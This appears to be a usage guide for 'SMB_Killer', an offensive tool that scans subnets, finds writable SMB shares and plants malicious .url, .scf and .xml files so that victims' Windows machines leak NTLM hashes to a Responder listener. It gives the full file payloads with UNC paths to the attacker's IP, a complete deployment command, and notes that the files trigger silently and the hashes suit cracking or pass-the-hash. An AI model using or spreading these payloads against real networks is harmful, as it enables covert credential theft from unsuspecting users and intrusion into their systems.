# SMB_Killer Usage Guide

## Command Line Arguments

### `-r` / `--RHOST` (Remote Host)
- **What it is**: The target SMB server IP address or CIDR subnet range
- **Examples**:
  - Single IP: `-r 10.0.0.184`
  - Subnet: `-r 10.0.0.0/24`
  - Larger subnet: `-r 192.168.0.0/16`

### `-l` / `--LHOST` (Local Host)
- **What it is**: Your attacker machine's IP address where Responder will run
- **Purpose**: This IP is embedded in the malicious files so victims connect to YOUR machine
- **Example**: `-l 192.168.1.50`

---

## Password Handling with Special Characters

The tool now properly handles passwords with special characters using shell escaping. You can use passwords with:
- Spaces: `"My Password 123"`
- Special characters: `P@ssw0rd!`, `$ecure#123`, `test&pass`
- Quotes: `'password'` or `"password"`
- Shell metacharacters: `|`, `;`, `&`, `$`, etc.

**Examples:**
```bash
# Password with special characters - use quotes if needed
-U josh -P "P@ssw0rd!"

# Password with spaces
-U josh -P "My Password 123"

# Password with dollar sign
-U josh -P '$ecure#123'

# Password with ampersand
-U josh -P "test&pass"
```

**Note**: The tool automatically escapes special characters, so you can pass passwords directly. If your password contains spaces or special shell characters, wrap it in quotes on the command line.

---

## How the Files Trigger Responder

When victims open the malicious files, Windows attempts to access UNC paths (Universal Naming Convention) that point to your attacker machine. This triggers SMB authentication attempts that Responder captures.

### 1. **URL File** (`@evil.url` or custom name)
```ini
[InternetShortcut]
URL=whatever
WorkingDirectory=whatever
IconFile=\\192.168.1.50\%USERNAME%.icon
IconIndex=1
```

**What triggers it**: The `IconFile` line points to `\\YOUR_IP\%USERNAME%.icon`
- When Windows displays the shortcut, it tries to load the icon
- This triggers an SMB connection to your IP
- `%USERNAME%` is a Windows environment variable that gets expanded

### 2. **SCF File** (`@evil.scf` or custom name)
```ini
[Shell]
Command=2
IconFile=\\192.168.1.50\tools\nc.ico
[Taskbar]
Command=ToggleDesktop
```

**What triggers it**: The `IconFile` line points to `\\YOUR_IP\tools\nc.ico`
- SCF files are Shell Command Files used for desktop shortcuts
- When Windows renders the file icon, it tries to fetch it via SMB
- This happens automatically when the file is viewed in Explorer

### 3. **XML File** (`@evil.xml` or custom name)
```xml
<?xml version='1.0' encoding='UTF-8' standalone='yes'?>
<?mso-application progid='Word.Document'?>
<?xml-stylesheet type='text/xsl' href='\\192.168.1.50\evil.xsl' ?>
```

**What triggers it**: The `href` attribute points to `\\YOUR_IP\evil.xsl`
- When opened in Word/Office, it tries to load the external XSL stylesheet
- This triggers an SMB connection to fetch the stylesheet
- Office applications automatically authenticate via SMB

---

## How Responder Captures Hashes

1. **Victim opens the file** (double-clicks, views in Explorer, opens in Office)
2. **Windows sees the UNC path** (`\\YOUR_IP\...`)
3. **Windows attempts SMB authentication** to your IP address
4. **Responder intercepts the connection** and responds as an SMB server
5. **Responder captures the NTLM hash** during the authentication handshake
6. **You get the hash** which can be cracked or used for pass-the-hash attacks

---

## Complete Example

```bash
# Scan subnet, enumerate with credentials, deploy all files
python3 SMB_Killer.py \
  -r 10.0.0.0/24 \
  -l 192.168.1.50 \
  -i eth0 \
  -U josh \
  -P "P@ssw0rd!123" \
  --enumerate \
  -A \
  --name @important
```

This will:
1. Scan all IPs in `10.0.0.0/24`
2. Find SMB-enabled hosts
3. Enumerate shares using `josh` credentials
4. Check write permissions
5. Create files: `@important.url`, `@important.scf`, `@important.xml`
6. Deploy all 3 files to all writable shares
7. Each file points to `\\192.168.1.50\...` which triggers Responder

---

## Why This Works

- **No user interaction needed**: Files trigger automatically when viewed
- **Works in Explorer**: Just browsing the share can trigger it
- **Office integration**: XML files work when opened in Word/Excel
- **Icon loading**: Windows automatically tries to load icons via SMB
- **Silent**: Victims may not notice the SMB connection attempt

